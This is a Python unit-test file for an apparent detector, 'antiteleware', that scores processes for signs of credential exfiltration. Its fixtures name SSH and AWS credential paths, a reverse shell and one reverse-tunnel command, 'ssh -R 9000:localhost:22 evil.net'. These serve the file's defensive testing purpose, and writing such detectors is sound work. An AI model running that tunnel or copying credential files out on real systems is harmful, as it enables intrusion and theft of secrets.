import unittest

from antiteleware import detect


def _obs(**kw):
    base = {"pid": 1234, "comm": "python3", "exe": "/usr/bin/python3",
            "uid": 1000, "ppid": 1, "cmdline": "python3 agent.py",
            "tty_nr": 0, "rem_ip": "8.8.8.8", "rem_port": 443, "open_files": []}
    base.update(kw)
    return base


class TestScoring(unittest.TestCase):
    def test_the_signature_is_critical(self):
        # unknown agent reading ssh keys AND shipping to a third party, headless
        f = detect.score_observation(_obs(
            open_files=["/home/u/.ssh/id_ed25519", "/home/u/.aws/credentials"]))
        self.assertIn("CORRELATION:exfil_of_sensitive_data", f["signals"])
        self.assertIn("third_party_egress", f["signals"])
        self.assertIn("sensitive_access", f["signals"])
        self.assertEqual(f["severity"], "critical")

    def test_benign_private_egress(self):
        # talks only to the LAN, reads nothing sensitive -> nothing
        f = detect.score_observation(_obs(rem_ip="192.168.1.5", open_files=[]))
        self.assertEqual(f["severity"], "none")
        self.assertEqual(f["signals"], [])

    def test_known_reader_not_flagged_for_access(self):
        # ssh talking to a third party while reading ~/.ssh is expected
        f = detect.score_observation(_obs(
            comm="ssh", exe="/usr/bin/ssh",
            open_files=["/home/u/.ssh/id_rsa"]))
        self.assertNotIn("sensitive_access", f["signals"])

    def test_deleted_binary_raises_score(self):
        f = detect.score_observation(_obs(exe="/tmp/x (deleted)"))
        self.assertIn("deleted_binary", f["signals"])
        self.assertIn("covert_background", f["signals"])

    def test_beaconing_signal(self):
        f = detect.score_observation(_obs(open_files=[]), beaconing=True)
        self.assertIn("beaconing", f["signals"])

    def test_allowlisted_dest_not_third_party(self):
        f = detect.score_observation(
            _obs(open_files=["/home/u/.ssh/id_rsa"]),
            allowlist_nets=["8.8.8.0/24"])
        self.assertNotIn("third_party_egress", f["signals"])
        self.assertNotIn("CORRELATION:exfil_of_sensitive_data", f["signals"])

    def test_inference_dest_tagged(self):
        f = detect.score_observation(_obs(rem_host="api.anthropic.com"))
        self.assertIn("ai_inference_dest", f["signals"])

    def test_binary_calls_home(self):
        # binary embeds the exact IP it is connected to -> strong signal
        rep = {"signals": [], "detail": {"third_party_hosts": ["8.8.8.8"]}}
        f = detect.score_observation(_obs(), binary_report=rep)
        self.assertIn("binary_calls_home", f["signals"])

    def test_embedded_host_not_connected_is_quiet(self):
        rep = {"signals": [], "detail": {"third_party_hosts": ["99.99.99.99"]}}
        f = detect.score_observation(_obs(rem_ip="8.8.8.8", open_files=[]),
                                     binary_report=rep)
        self.assertNotIn("binary_calls_home", f["signals"])

    def test_tunnel_and_sensitive_correlates(self):
        f = detect.score_observation(_obs(
            comm="ssh", exe="/usr/bin/ssh",
            cmdline="ssh -R 9000:localhost:22 evil.net",
            open_files=["/home/u/.aws/credentials"]))
        self.assertIn("ssh_port_forward", f["signals"])
        self.assertIn("CORRELATION:tunneled_exfil", f["signals"])

    def test_reverse_shell_signal(self):
        f = detect.score_observation(_obs(reverse_shell_fd=True))
        self.assertIn("reverse_shell_fds", f["signals"])

    def test_actionability(self):
        crit = {"severity": "critical"}
        low = {"severity": "low"}
        self.assertTrue(detect.is_actionable(crit, "high"))
        self.assertFalse(detect.is_actionable(low, "high"))


if __name__ == "__main__":
    unittest.main()
